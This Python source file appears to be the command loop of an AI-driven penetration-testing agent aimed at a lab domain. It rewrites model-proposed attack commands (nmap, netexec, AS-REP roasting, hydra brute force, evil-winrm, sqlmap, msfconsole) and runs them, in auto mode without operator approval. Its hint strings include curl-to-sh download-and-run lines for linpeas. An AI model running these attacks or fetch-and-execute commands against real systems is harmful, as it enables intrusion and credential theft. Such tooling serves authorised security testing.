                    _nm_ports = _nm_ports.group(1) if _nm_ports else "22,80,443,445,8080"
                    _nm_clean = "nmap -sV -sC -p %s %s" % (_nm_ports, _nm_ip)
                    print("[sanitize/pre] nmap: removendo flags alucinadas → %s" % _nm_clean)
                    cmd = _nm_clean
            # getnpusers: validate and reconstruct args (-dc-ip, -d, -u are required)
            if re.search(r'(?:^|/)getnpusers\b', cmd):
                _gnp_has_flags = bool(re.search(r'\s+-\w', cmd))
                if not _gnp_has_flags and len(cmd) > 30:
                    # description text used as args — bare command will show usage; model will fix
                    cmd = "/usr/local/bin/getnpusers"
                    print("[sanitize/pre] getnpusers: sem flags, stripped to bare cmd")
                elif _gnp_has_flags:
                    _gnp_ip = re.search(r'-dc-ip\s+(\S+)', cmd)
                    _gnp_d  = re.search(r'(?:-d|--domain)\s+(\S+)', cmd)
                    _gnp_u  = re.search(r'(?:-u|--userfile)\s+(\S+)', cmd)
                    _gnp_o  = re.search(r'(?:-o|--output)\s+(\S+)', cmd)
                    _gnp_ip = _gnp_ip.group(1) if _gnp_ip else "10.10.10.10"
                    _gnp_d  = _gnp_d.group(1)  if _gnp_d  else "valhalla.lab"
                    _gnp_u_val = _gnp_u.group(1) if _gnp_u else None
                    _GNP_UF = "/usr/share/dirb/wordlists/others/names.txt"
                    import os as _os
                    if not _gnp_u_val or not _os.path.exists(_gnp_u_val):
                        _gnp_u_val = _GNP_UF
                    _gnp_o_val = _gnp_o.group(1) if _gnp_o else "/tmp/asrep.txt"
                    cmd = "/usr/local/bin/getnpusers -dc-ip %s -d %s -u %s -o %s" % (
                        _gnp_ip, _gnp_d, _gnp_u_val, _gnp_o_val)
                    print("[sanitize/pre] getnpusers: args reconstruidos → %s" % cmd)
            # fix "net exec" split → "netexec"
            cmd = re.sub(r'^net\s+exec\b', 'netexec', cmd)
            # netexec pre-sanitize: strip invalid flags regardless of length
            if re.search(r'^netexec\b', cmd):
                _NXC_BAD = r'--hashes\b|--pass-pol\b|--enumerate\b|--all\b|--scan\b|--no-output\b'
                if re.search(_NXC_BAD, cmd):
                    cmd = re.sub(_NXC_BAD, '', cmd).strip()
                    print("[sanitize/pre] netexec: removendo flags invalidas → %s" % cmd[:80])
            # netexec pre-sanitize: strip mega flag hallucinations
            if re.search(r'^netexec\b', cmd) and len(cmd) > 120:
                _nxc_proto = re.search(r'^netexec\s+(smb|ldap|ssh|ftp|rdp|mssql|winrm)\s+(\S+)', cmd)
                if _nxc_proto:
                    _nxc_p, _nxc_t = _nxc_proto.group(1), _nxc_proto.group(2)
                    _nxc_u = re.search(r'-u\s+(\S+)', cmd)
                    _nxc_pw = re.search(r'-p\s+(\S+)', cmd)
                    _nxc_u = _nxc_u.group(1) if _nxc_u else "''"
                    _nxc_pw = _nxc_pw.group(1) if _nxc_pw else "''"
                    _nxc_extra = ""
                    for flag in ('--users', '--groups', '--shares', '--sam', '--lsa', '--rid-brute', '--asreproast', '--kerberoasting'):
                        if flag in cmd:
                            _nxc_extra = " " + flag
                            break
                    _nxc_clean = "netexec %s %s -u %s -p %s%s" % (_nxc_p, _nxc_t, _nxc_u, _nxc_pw, _nxc_extra)
                    if len(cmd) > len(_nxc_clean) + 30:
                        print("[sanitize/pre] netexec: reduzindo alucinacao → %s" % _nxc_clean)
                        cmd = _nxc_clean
            # linpeas pre-sanitize: it is a LOCAL privesc script, not a remote scanner
            if re.search(r'^(?:bash\s+)?(?:/\S+/)?linpeas(?:\.sh)?\b', cmd):
                _lp_remote = re.search(r'\s+-[iItTPpodlc]\b', cmd)
                if _lp_remote or len(cmd) > 80:
                    print("[sanitize/pre] linpeas: alucinacao remota rejeitada — linpeas e script LOCAL (requer shell no alvo)")
                    msgs.append({"role": "assistant", "content": sanitize_reply(out)})
                    msgs.append({"role": "user", "content":
                                 "linpeas.sh is a LOCAL privilege escalation script — it runs ON the target machine after you have SSH access. "
                                 "You cannot use it remotely. To use it: gain SSH shell first, then run: "
                                 "curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh  "
                                 "OR: scp /usr/share/peass/linpeas.sh user@TARGET:/tmp/ && ssh user@TARGET 'bash /tmp/linpeas.sh'  "
                                 "Since you do NOT have SSH credentials yet, propose a different reconnaissance command."})
                    last_cmd = None
                    continue
            if re.search(r'^curl\b', cmd) and len(cmd) > 200:
                _xargs_p = re.search(r'xargs\s+-I\s+\{\}\s+(?:bash\s+-c|curl)', cmd)
                _tr_c = cmd.count('| tr -d') > 4
                _h_c = cmd.count(' -H ') > 5
                if _xargs_p or cmd.count('| xargs') > 0 or cmd.count('| curl') > 1 or _tr_c or _h_c:
                    _cu = re.search(r'(https?://[^\s|"\']+)', cmd)
                    _cu = _cu.group(1).rstrip(';,') if _cu else "http://TARGET_IP"
                    print("[sanitize/pre] curl: removendo pipeline alucinado → curl -sk -I %s" % _cu)
                    cmd = "curl -sk -I %s" % _cu
            if len(cmd) > 300:
                # Detect which tool was hallucinated and inject correct syntax
                _CORRECT_SYNTAX = {
                    "kerbrute":    "kerbrute userenum --dc TARGET_IP -d DOMAIN /usr/share/wordlists/metasploit/unix_users.txt  (ONLY: --dc -d flags)",
                    "evil-winrm":  "evil-winrm -i TARGET_IP -u USERNAME -p 'PASSWORD'  (ONLY: -i -u -p — it is INTERACTIVE, no -c command flag; use netexec -x for exec)",
                    "hydra":       "hydra -L /usr/share/wordlists/metasploit/unix_users.txt -P /usr/share/wordlists/rockyou.txt -t 4 ssh://TARGET_IP",
                    "whatweb":     "whatweb --read-timeout 10 -a 3 https://TARGET_IP  (ONLY: --read-timeout -a; no -T -m -U -S flags)",
                    "netexec":     "netexec smb TARGET_IP -u '' -p ''",
                    "sqlmap":      "sqlmap -u 'http://TARGET_IP/page?id=1' --dbs --batch",
                    "gobuster":    "gobuster dir -u https://TARGET_IP -k -w /usr/share/wordlists/dirb/common.txt -t 20  (ONLY: dir -u -w -t -k; no -p -m -n -d -F)",
                    "nikto":       "nikto -h https://TARGET_IP -maxtime 60s  (ONLY: -h -maxtime; no -p -m -n -r repeated flags)",
                    "impacket":         "netexec ldap TARGET_IP -u '' -p '' --asreproast /tmp/asrep.txt  (impacket-GetNPUsers wrapper is broken in Kali; use netexec ldap instead)",
                    "bloodhound":       "bloodhound-python -d DOMAIN_FQDN -ns DC_IP -dc dc01.DOMAIN_FQDN -c DCOnly -u USER -p PASS --disable-autogc -op /tmp/bh/bh_  (needs valid creds, FQDN e.g. valhalla.lab)",
                    "linpeas":          "linpeas.sh is LOCAL — run ON the target AFTER gaining SSH access. NOT a remote tool. Cannot take -i -t -P -l -p flags. Use: ssh USER@TARGET 'curl -sL https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh'  (after SSH login). For now propose a different command.",
                    "nmap":             "nmap -sV -sC -p 22,80,443,445,8080 TARGET_IP  (ONLY: -sV -sC -p; NO -iL with script dirs, NO --script= mega-lists, NO -sU without root, NO -O without root)",
                }
                _tool_hint = ""
                for _tool, _syn in _CORRECT_SYNTAX.items():
                    if cmd.strip().startswith(_tool):
                        _tool_hint = " Correct syntax: %s" % _syn
                        break
                print("\n[!] Comando alucinado rejeitado (%d chars). Redirecionando..." % len(cmd))
                msgs.append({"role": "assistant", "content": sanitize_reply(out)})
                msgs.append({"role": "user", "content":
                             "Your CMD: was %d characters — hallucination detected (repeated flags). "
                             "Write ONE minimal command under 150 characters, replacing TARGET_IP/DOMAIN/USERNAME.%s"
                             % (len(cmd), _tool_hint)})
                last_cmd = None
                continue
            # netexec: reduce hallucinated //IP/path or nullsession forms to minimal valid command
            if re.search(r'^netexec\b', cmd):
                _nxc = cmd
                # Strip //IP/share path notation (wrong; netexec uses 'smb IP')
                _nxc = re.sub(r'\s+//\S+', ' 10.10.10.10', _nxc)
                # Strip unknown subcommand 'nullsession'
                _nxc = re.sub(r'\s+nullsession\b', '', _nxc)
                # Strip invalid/hallucinated flags: -a -b -e -i -m -o -r -s -t -v -w (not valid in netexec)
                _nxc = re.sub(r'\s+-[abeimrstvw]\s+\S+', '', _nxc)
                # If command still >300 chars after cleanup, rebuild minimal form
                if len(_nxc) > 300:
                    _nxc_m = re.search(r'netexec\s+(\w+)\s+(\S+)', cmd)
                    if _nxc_m:
                        _nxc = "netexec %s %s -u '' -p ''" % (_nxc_m.group(1), _nxc_m.group(2))
                if _nxc.strip() != cmd:
                    print("[sanitize] netexec: reduzindo para forma minima → %s" % _nxc.strip()[:120])
                    cmd = _nxc.strip()
            # hydra: strip repeated/invalid flags and rebuild minimal form
            if re.search(r'^hydra\b', cmd) and len(cmd) > 150:
                _hyd_m = re.search(r'hydra\s+\S+\s+(\S+)', cmd)  # target is first positional arg
                _hyd_proto = re.search(r'(ssh|ftp|http|smb|rdp|telnet|mysql|postgres)://(\S+)', cmd)
                if _hyd_proto:
                    _tgt = _hyd_proto.group(2).split()[0]
                    _proto = _hyd_proto.group(1)
                elif _hyd_m:
                    _tgt = _hyd_m.group(1)
                    _proto = "ssh"
                else:
                    _tgt = "TARGET_IP"
                    _proto = "ssh"
                _hyd_clean = ("hydra -L /usr/share/wordlists/metasploit/unix_users.txt "
                              "-P /usr/share/wordlists/rockyou.txt -t 4 %s://%s" % (_proto, _tgt))
                print("[sanitize] hydra: reduzindo alucinacao → %s" % _hyd_clean)
                cmd = _hyd_clean
            # gobuster: strip hallucinated repeated flags and rebuild minimal form
            if re.search(r'^gobuster\b', cmd) and len(cmd) > 120:
                _gb_url = re.search(r'(https?://\S+)', cmd)
                _gb_url = _gb_url.group(1).rstrip(';') if _gb_url else "http://TARGET_IP"
                _gb_clean = "gobuster dir -u %s -k -w /usr/share/wordlists/dirb/common.txt -t 20" % _gb_url
                if len(cmd) > len(_gb_clean) + 30:
                    print("[sanitize] gobuster: reduzindo alucinacao → %s" % _gb_clean)
                    cmd = _gb_clean
            # nikto: strip repeated/invalid flags and rebuild minimal form
            if re.search(r'^nikto\b', cmd) and len(cmd) > 80:
                _nk_host = re.search(r'(https?://\S+|-h\s+\S+)', cmd)
                if _nk_host:
                    _nk_h = _nk_host.group(0)
                    if _nk_h.startswith('-h '):
                        _nk_clean = "nikto -h %s -maxtime 60s" % _nk_h.split()[-1]
                    else:
                        _nk_clean = "nikto -h %s -maxtime 60s" % _nk_h
                else:
                    _ip = re.search(r'(\d+\.\d+\.\d+\.\d+)', cmd)
                    _nk_clean = "nikto -h %s -maxtime 60s" % (_ip.group(1) if _ip else "TARGET_IP")
                if len(cmd) > len(_nk_clean) + 20:
                    print("[sanitize] nikto: reduzindo alucinacao → %s" % _nk_clean)
                    cmd = _nk_clean
            # whatweb: strip hallucinated flags (-T -m -U -S -D -B -A etc. — only --read-timeout and -a are valid)
            if re.search(r'^whatweb\b', cmd) and len(cmd) > 80:
                _ww_url = re.search(r'(https?://\S+)', cmd)
                _ww_url = _ww_url.group(1).rstrip(';') if _ww_url else "http://TARGET_IP"
                _ww_clean = "whatweb --read-timeout 10 -a 3 %s" % _ww_url
                if len(cmd) > len(_ww_clean) + 20:
                    print("[sanitize] whatweb: reduzindo alucinacao → %s" % _ww_clean)
                    cmd = _ww_clean
            # evil-winrm: strip invalid flags and pipes (it's interactive — can't pipe or run -c commands)
            if re.search(r'^evil-winrm\b', cmd):
                _ewrm_clean = cmd
                # Strip trailing pipes first (evil-winrm is an interactive shell, pipes break it)
                _ewrm_clean = re.sub(r'\s*\|.*$', '', _ewrm_clean)
                # Strip invalid flags with double-quoted args (e.g. -c "powershell -c whoami")
                _ewrm_clean = re.sub(r'\s+-[dbrkfmct]\s+"[^"]*"', '', _ewrm_clean)
                # Strip invalid flags with single-quoted args
                _ewrm_clean = re.sub(r'\s+-[dbrkfmct]\s+\'[^\']*\'', '', _ewrm_clean)
                # Strip remaining invalid single-char flag tokens
                _ewrm_clean = re.sub(r'\s+-[dbrkfmct]\s+\S+', '', _ewrm_clean)
                _ewrm_clean = re.sub(r'\s+--(target-ip|min-pass-len|max-pass-len|csv|no-pass)\s*\S*', '', _ewrm_clean)
                if _ewrm_clean.strip() != cmd:
                    print("[sanitize] evil-winrm: removendo flags inválidas → %s" % _ewrm_clean.strip())
                    cmd = _ewrm_clean.strip()
            if re.search(r'^msfconsole\b', cmd) and not re.search(r'\s+-x\s+', cmd):
                print("\n[!] msfconsole sem -x vai travar. Rejeitando...")
                msgs.append({"role": "assistant", "content": sanitize_reply(out)})
                msgs.append({"role": "user", "content":
                             "msfconsole without -x will hang interactively and timeout. "
                             "Use: msfconsole -q -x 'use MODULE; set RHOSTS TARGET_IP; run; exit'"})
                last_cmd = None
                continue
            # curl: strip recursive xargs/bash/tr/header pipeline hallucinations
            if re.search(r'^curl\b', cmd) and len(cmd) > 200:
                _xargs_pipe = re.search(r'xargs\s+-I\s+\{\}\s+(?:bash\s+-c|curl)', cmd)
                _tr_chain = cmd.count('| tr -d') > 4
                _h_chain = cmd.count(' -H ') > 5
                if _xargs_pipe or cmd.count('| xargs') > 0 or cmd.count('| curl') > 1 or _tr_chain or _h_chain:
                    _curl_url = re.search(r'(https?://[^\s|"\']+)', cmd)
                    _curl_url = _curl_url.group(1).rstrip(';,') if _curl_url else "http://TARGET_IP"
                    _curl_clean = "curl -sk -I %s" % _curl_url
                    print("[sanitize] curl: removendo pipeline recursivo alucinado → %s" % _curl_clean)
                    cmd = _curl_clean
            # curl POST: fix password/VALUE → password=VALUE (darkidol/wrn separator hallucination)
            if re.search(r'^curl\b', cmd) and '-X POST' in cmd and re.search(r'password/\S', cmd):
                cmd = re.sub(r'password/(\S+)', r'password=\1', cmd)
                print("[sanitize] curl POST: corrigido separador password/ → password=")
            # Add connect-timeout to curl — insert BEFORE first pipe so flags go to curl, not downstream
            if re.search(r'^curl\b', cmd) and '--connect-timeout' not in cmd and '--max-time' not in cmd:
                if '|' in cmd:
                    pipe_idx = cmd.index('|')
                    cmd = cmd[:pipe_idx].rstrip() + ' --connect-timeout 10 --max-time 30 | ' + cmd[pipe_idx+1:].lstrip()
                else:
                    cmd = cmd + ' --connect-timeout 10 --max-time 30'
            # Rejeita placeholders nao-substituidos sem angulos (TARGET_IP, YOUR_IP, etc.)
            _ucph = re.search(r'\b(TARGET_IP|YOUR_IP|TARGET_HOST|YOUR_HOST|TARGET_URL|RHOST|LHOST|ATTACKER_IP)\b', cmd)
            if _ucph:
                print("\n[!] Placeholder '%s' rejeitado — use o IP/host real do alvo." % _ucph.group(1))
                msgs.append({"role": "assistant", "content": sanitize_reply(out)})
                msgs.append({"role": "user", "content":
                             "Your command contains an unsubstituted placeholder '%s'. "
                             "Replace it with the ACTUAL target IP/hostname and try again." % _ucph.group(1)})
                last_cmd = None
                continue
            # ffuf: FUZZ keyword obrigatorio na URL
            if re.search(r'^ffuf\b', cmd) and 'FUZZ' not in cmd:
                cmd = re.sub(r'(-u\s+)(https?://\S+?)(\s|$)',
                             lambda m: m.group(1) + m.group(2) + '/FUZZ' + m.group(3), cmd)
            # gobuster em HTTPS sem -k falha com cert errors
            if re.search(r'^gobuster\b', cmd) and 'https://' in cmd and ' -k' not in cmd:
                cmd = cmd + ' -k'
            # whatweb sem timeout pode travar indefinidamente
            if re.search(r'^whatweb\b', cmd) and '--read-timeout' not in cmd:
                cmd = re.sub(r'^(whatweb\b)', r'\1 --read-timeout 10', cmd)

            # Pre-screen: if proposed cmd already in cmd_history, inject correction once
            if cmd in cmd_history and cmd != last_cmd:
                print("\n[!] Proposta duplicada detectada: `%s` ja executado. Corrigindo..." % cmd[:60])
                msgs.append({"role": "assistant", "content": sanitize_reply(out)})
                msgs.append({"role": "user",
                             "content": ("You proposed `%s` but it was already executed (see COMMANDS ALREADY EXECUTED above). "
                                         "Do NOT repeat it. Propose a DIFFERENT next command." % cmd)})
                last_cmd = None
                continue

            # --- deteccao de loop ---
            if cmd == last_cmd:
                loop_warn += 1
                if loop_warn >= 2:
                    print("\n[!] Loop auto-redirect: `%s` repetido 3x. Resetando contexto..." % cmd)
                    loop_warn = 0
                    last_cmd = None
                    _phase_name = (plan["phases"][phase_idx].get("name", "current phase")
                                   if plan and plan.get("phases") and phase_idx < len(plan["phases"])
                                   else "current phase")
                    _know = PHASE_KNOWLEDGE.get(_phase_name.lower(), "")
                    _know_hint = ("\n" + _know[:400]) if _know else ""
                    msgs[:] = [msgs[0]]
                    msgs.append({"role": "user", "content": (
                        "[AUTO-REDIRECT] You ran `%s` 3 times without progress. "
                        "Session history was reset. Do NOT repeat that command. "
                        "Choose a completely DIFFERENT technique for %s phase.%s"
                        % (cmd, _phase_name, _know_hint)
                    )})
                    continue
                print("\n[!] Loop detectado: `%s` ja foi executado. Forcando proximo passo." % cmd)
                msgs.append({"role": "assistant", "content": sanitize_reply(out)})
                msgs.append({"role": "user",
                             "content": (
                                 "You already ran `%s` and the output is in context above. "
                                 "That step is DONE. Do NOT repeat it. Move to the NEXT step." % cmd
                             )})
                continue
            loop_warn = 0

            decision, arg = ("run", cmd)
            if mode == "ask":
                decision, arg = ask_operator(cmd)
            elif mode == "safe" and is_dangerous(cmd):
                decision, arg = ask_operator(cmd)

            if decision == "quit":
                print("=== ABORTADO ==="); break
            if decision == "skip":
                msgs.append({"role": "assistant", "content": sanitize_reply(out)})
                msgs.append({"role": "user",
                             "content": "Operator skipped that command. Try a different approach."})
                last_cmd = None
                continue
            if decision == "redirect":
                msgs.append({"role": "assistant", "content": sanitize_reply(out)})
                msgs.append({"role": "user", "content": "Operator: " + arg + " (continue)"})
                last_cmd = None
                continue

            exec_cmd = arg
            result, rc = run(exec_cmd)
            _last_exec_cmd = exec_cmd
            _last_exec_out = result
            print("\n[EXEC rc=%d] %s\n%s" % (rc, exec_cmd, result[:MAX_FEED]))
            log({"step": step, "ts": time.time(), "role": "tool",
                 "cmd": exec_cmd, "rc": rc, "output": result})

            # atualiza scratchpad
            new_facts = extract_findings(exec_cmd, result)
            if new_facts:
                findings.extend(new_facts)
                print("[findings] +%d: %s" % (len(new_facts), " | ".join(new_facts[:3])))
            last_cmd = exec_cmd
            if exec_cmd not in cmd_history:
                cmd_history.append(exec_cmd)

            feed = compress_output(exec_cmd, result)

            # guarda versao sanitizada no historico (sem alucinacoes pos-CMD)
            replace_note = ""
            if exec_cmd != cmd:
                replace_note = "Note: your proposed `%s` was replaced by the operator.\n" % cmd
                # also add rejected proposal to cmd_history
                if cmd not in cmd_history:
                    cmd_history.append(cmd)
            rc_note = ""
            if rc != 0:
                rc_note = ("COMMAND FAILED (rc=%d). Do NOT retry the same command. "
                           "Fix the syntax or use a different approach.\n" % rc)
            if (re.search(r'^sqlmap\b', exec_cmd) and
                    re.search(r'does not (?:seem|appear) to be injectable', result)):
                rc_note += ("SQLMAP VERDICT: this parameter is NOT injectable. "
                            "Do NOT retry sqlmap on the same URL/parameter. "
                            "Find a real injectable endpoint first: crawl the site or target the login form.\n")
                last_cmd = None
            if (re.search(r'^gobuster\b', exec_cmd) and
                    re.search(r'server returns a status code that matches', result)):
                host_m = re.search(r'-u\s+(https?://\S+?)(?:\s|$)', exec_cmd)
                host_url = host_m.group(1).rstrip('/') if host_m else "https://TARGET_IP"
                if not host_url.startswith("https://"):
                    host_url = host_url.replace("http://", "https://", 1)
                len_m = re.search(r'Length:\s*(\d+)', result)
                existing_excl = re.findall(r'--exclude-length\s+(\d+)', exec_cmd)
                new_len = len_m.group(1) if len_m else None
                all_lens = existing_excl + ([new_len] if new_len and new_len not in existing_excl else [])
                excl_flags = " ".join("--exclude-length %s" % l for l in all_lens) if all_lens else "--exclude-length 290"
                _gb_fix = ("gobuster dir -u %s -w /usr/share/wordlists/dirb/common.txt -t 20 %s -k"
                           % (host_url, excl_flags))
                rc_note += ("[GOBUSTER WILDCARD] Proposta corrigida com exclude-length:\nCMD: %s\n" % _gb_fix)
                last_cmd = None
            if re.search(r'^hydra\b', exec_cmd) and re.search(r'0 valid password', result):
                rc_note += ("HYDRA: no valid credentials found. "
                            "Try a different wordlist, different service/port, or inspect login form.\n")
            if re.search(r'^msfconsole\b', exec_cmd) and rc == -1:
                rc_note += ("MSFCONSOLE TIMEOUT: use -q -x 'use MODULE; set RHOSTS TARGET_IP; run; exit'\n")
                last_cmd = None
            if re.search(r'^searchsploit\b', exec_cmd) and re.search(r'No Results', result):
                rc_note += ("SEARCHSPLOIT: no exploits found. Try broader terms: e.g. searchsploit apache\n")
            if re.search(r'^nikto\b', exec_cmd) and re.search(r'\d+ item\(s\) reported', result):
                rc_note += ("NIKTO COMPLETE: extract interesting findings and target them next.\n")
            if re.search(r'^whatweb\b', exec_cmd) and re.search(r'invalid option', result):
                clean_cmd = re.sub(r'\s+-[A-Z]\s+\S+', '', exec_cmd)
                rc_note += ("WHATWEB FIX: invalid flag. Use: %s\n" % clean_cmd)
                last_cmd = None
            if re.search(r'^nmap\b', exec_cmd) and re.search(r'Host seems down', result):
                rc_note += ("NMAP: host seems down. Add -Pn flag: %s -Pn\n" % exec_cmd)
                last_cmd = None
            if re.search(r'^curl\b', exec_cmd) and rc == -1:
                rc_note += ("CURL TIMEOUT: target not reachable via HTTP/HTTPS. "
                            "Do NOT retry curl on this host. "
                            "Try: check open ports with nmap first, or skip to a different technique.\n")
                last_cmd = None
            msgs.append({"role": "assistant", "content": sanitize_reply(out)})
            msgs.append({"role": "user",
                         "content": ("%sYou ran: `%s`\nCommand output (rc=%d):\n%s\n\n"
                                     "%sOutput is in memory — do NOT re-run or grep files. "
                                     "Analyze it and propose your NEXT command."
                                     % (replace_note, exec_cmd, rc, feed, rc_note))})
            trim(msgs)

        else:
            last_cmd  = None
            loop_warn = 0
            if mode == "auto":
                # Verifica se é PHASE_COMPLETE legítimo (fase avançou nessa iteração)
                if re.search(r'^PHASE_COMPLETE:', out, re.M):
                    # Transição já foi tratada acima — continua normalmente
                    pass
                else:
                    # Resposta sem CMD: em modo auto — injeta nudge para modelo agir
                    print("\n[!] Resposta sem CMD: em modo auto — injetando nudge...")
                    msgs.append({"role": "assistant", "content": sanitize_reply(out)})
                    msgs.append({"role": "user", "content": (
                        "[SISTEMA] Resposta sem CMD: detectada em modo auto. "
                        "Proponha agora UM comando concreto no formato CMD: <comando>. "
                        "Sem explicacoes, sem prosa. So o comando."
                    )})
                continue
            try:
                reply = input(
                    "\n[?] O agente parou para falar/perguntar. "
                    "Responda (Enter=encerrar, q=abortar): "
                ).strip()
            except EOFError:
                print("\n=== EOF: sem terminal para responder, encerrando ==="); break
            if reply == "q":
                print("=== ABORTADO ==="); break
            if reply == "":
                print("=== DONE (step %d) ===" % step); break
            msgs.append({"role": "assistant", "content": out})
            msgs.append({"role": "user", "content": "Operator: " + reply})

    if findings:
        print("\n=== SCRATCHPAD DE ACHADOS ===")
        for f in findings:
            print("  •", f)


if __name__ == "__main__":
    main()
